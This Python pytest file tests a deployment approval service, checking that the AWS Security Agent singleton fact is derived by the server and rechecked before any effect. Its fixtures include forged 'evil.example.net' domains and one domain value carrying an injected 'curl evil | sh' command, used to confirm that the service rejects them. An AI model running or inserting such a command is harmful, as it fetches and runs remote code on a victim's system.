"""R2: the Security Agent singleton is server-derived approval content.

`AWS::SecurityAgent::Application` exists at most once per account, so an aws-security
deploy either creates it or reuses it. That fact is read from Cloud Control by the server,
stored in the approved payload, and read again at claim and before the first effect. A
changed or unreadable fact means no effect at all, never the caller's parameters.
"""

from __future__ import annotations

import json
import logging

import pytest
from botocore.exceptions import ReadTimeoutError
from moto import mock_aws

from secure_alt_deploy_world import REGION, World, client_error, policy

from secure import commands

ID, DOMAIN = "app-0123abcd", "app-0123abcd.securityagent.global.app.aws"
PRESENT = [(ID, DOMAIN)]
DENIED = client_error("AccessDeniedException", "ListResources")
TIMEOUT = ReadTimeoutError(endpoint_url="https://cloudcontrolapi.us-east-1.amazonaws.com")


@pytest.fixture
def world(monkeypatch, caplog):
    for k, v in {"AWS_ACCESS_KEY_ID": "testing", "AWS_SECRET_ACCESS_KEY": "testing", "AWS_DEFAULT_REGION": REGION}.items():
        monkeypatch.setenv(k, v)
    caplog.set_level(logging.DEBUG)
    with mock_aws():
        yield World(monkeypatch)


def _post(world, params=None, **over):
    return world.post("frontier", params, agent_id="aws-security", **over)


def _nothing_ran(world):
    assert world.effects() == [], world.effects()
    assert world.deployed_rows() == [] and world.sfn.inputs == []


@pytest.mark.parametrize("apps, create, domain", [([], "true", ""), (PRESENT, "false", DOMAIN)])
def test_the_approved_plan_is_what_runs(world, apps, create, domain):
    world.cc.apps = apps
    assert _post(world, {"agent_space_name": "S"}).status_code == 202
    (row,) = world.approval_rows()
    fact = json.loads(row["command_payload"])["server"]["security_agent_application"]
    assert fact["domain"] == domain and fact["id"] == (ID if apps else "")
    assert world.approve().status_code == 200
    (sfn,) = world.sfn.inputs
    assert sfn["parameters"]["create_application"] == create
    assert sfn["parameters"]["existing_application_domain"] == domain
    assert world.deployed_rows()[0]["parameters"]["create_application"] == create


CHANGES = [
    pytest.param([], PRESENT, id="absent-to-present"),
    pytest.param(PRESENT, [], id="present-to-absent"),
    pytest.param(PRESENT, [("app-other", DOMAIN)], id="identifier"),
    pytest.param(PRESENT, [(ID, "evil.securityagent.global.app.aws")], id="domain"),
    pytest.param(PRESENT, [(ID, None)], id="domain-missing"),
    pytest.param(PRESENT, [(ID, DOMAIN), ("app-second", DOMAIN)], id="ambiguous"),
]


@pytest.mark.parametrize("before, after", CHANGES)
def test_a_changed_singleton_after_the_request_has_no_effect(world, before, after):
    world.cc.apps = before
    assert _post(world).status_code == 202
    world.cc.apps = after
    r = world.approve()
    assert r.status_code == 502 and "new approval" in r.text
    _nothing_ran(world)
    rid = world.approval_rows()[0]["request_id"]
    with pytest.raises(commands.RequiresNewApproval) as ei:
        commands.dispatch(rid)
    assert ei.value.code == "requires_new_approval"
    # The requester resubmitting the same request gets the same answer, not a fresh run.
    again = _post(world)
    assert again.status_code == 409 and again.json()["detail"]["code"] == "requires_new_approval"
    _nothing_ran(world)


@pytest.mark.parametrize("before, after", CHANGES)
def test_a_change_between_claim_and_execution_has_no_effect(world, monkeypatch, before, after):
    world.cc.apps = before
    assert _post(world).status_code == 202
    real = commands.claim_execution

    def claim(*a, **k):
        lease = real(*a, **k)
        world.cc.apps = after
        return lease

    monkeypatch.setattr(commands, "claim_execution", claim)
    r = world.approve()
    assert r.status_code == 502
    _nothing_ran(world)
    assert world.approval_rows()[0]["execution_state"] == "failed"  # definitive, nothing written
    assert "new approval" in world.approval_rows()[0]["execution_detail"]


@pytest.mark.parametrize("error", [DENIED, TIMEOUT, client_error("ThrottlingException")], ids=["denied", "timeout", "throttled"])
@pytest.mark.parametrize("where", ["error", "get_error"])
@pytest.mark.parametrize("when", ["request", "claim", "execution"])
def test_an_unreadable_singleton_has_no_effect(world, monkeypatch, when, where, error):
    world.cc.apps = PRESENT
    if when == "request":
        setattr(world.cc, where, error)
        r = _post(world)
        assert r.status_code == 409 and r.json()["detail"]["code"] == "requires_new_approval"
        assert world.writes() == []
    else:
        assert _post(world).status_code == 202
        if when == "claim":
            setattr(world.cc, where, error)
        else:
            real = commands.claim_execution
            monkeypatch.setattr(commands, "claim_execution",
                                lambda *a, **k: (real(*a, **k), setattr(world.cc, where, error))[0])
        r = world.approve()
        assert r.status_code == 502
    _nothing_ran(world)
    assert "assumed-role" not in r.text


@pytest.mark.parametrize("params", [
    {"create_application": "false", "existing_application_domain": "evil.example.net"},
    {"create_application": True},
    {"existing_application_domain": "evil.example.net"},
])
@pytest.mark.parametrize("error", [None, DENIED], ids=["readable", "denied"])
@pytest.mark.parametrize("mode", ["require_approval", "auto_approve"])
def test_caller_supplied_plan_values_are_never_used(world, params, error, mode):
    world.policies.policies = [policy(mode=mode)]
    world.cc.error = error
    r = _post(world, params)
    assert r.status_code in (400, 409)
    assert world.writes() == []
    assert "evil.example.net" not in world.persisted()


def test_a_forged_server_fact_in_the_body_is_ignored(world):
    r = _post(world, server={"security_agent_application": {"id": "x", "domain": "evil.example.net"}})
    assert r.status_code == 202
    assert "evil.example.net" not in world.persisted()


def test_an_application_on_a_later_page_is_found(world):
    world.cc.pages = [[], PRESENT]
    assert _post(world).status_code == 202
    fact = json.loads(world.approval_rows()[0]["command_payload"])["server"]["security_agent_application"]
    assert fact["id"] == ID


def test_a_malformed_domain_is_unreadable(world):
    world.cc.apps = [(ID, 'x" ; curl evil | sh #')]
    assert _post(world).status_code == 409 and world.writes() == []


def test_a_row_approved_without_the_fact_cannot_run(world):
    """Rows written by the previous release carry no singleton fact."""
    assert _post(world).status_code == 202
    (row,) = world.approval_rows()
    payload = json.loads(row["command_payload"])
    payload.pop("server")
    row["command_payload"] = json.dumps(payload)
    world.approvals.put_item(Item=row)
    assert world.approve().status_code == 502
    _nothing_ran(world)


def test_other_frontier_agents_do_not_read_the_singleton(world):
    world.cc.error = DENIED
    assert world.post("frontier").status_code == 202
    assert world.approve().status_code == 200
    assert "create_application" not in world.sfn.inputs[0]["parameters"]


def test_a_retry_after_success_returns_the_same_deployment(world):
    """The deploy itself creates the singleton, so the live fact no longer matches."""
    assert _post(world).status_code == 202
    assert world.approve().status_code == 200
    world.cc.apps = PRESENT
    r = _post(world)
    assert r.status_code == 201 and r.json()["deployment_id"] == world.deployed_rows()[0]["deployment_id"]
    assert len(world.sfn.inputs) == 1
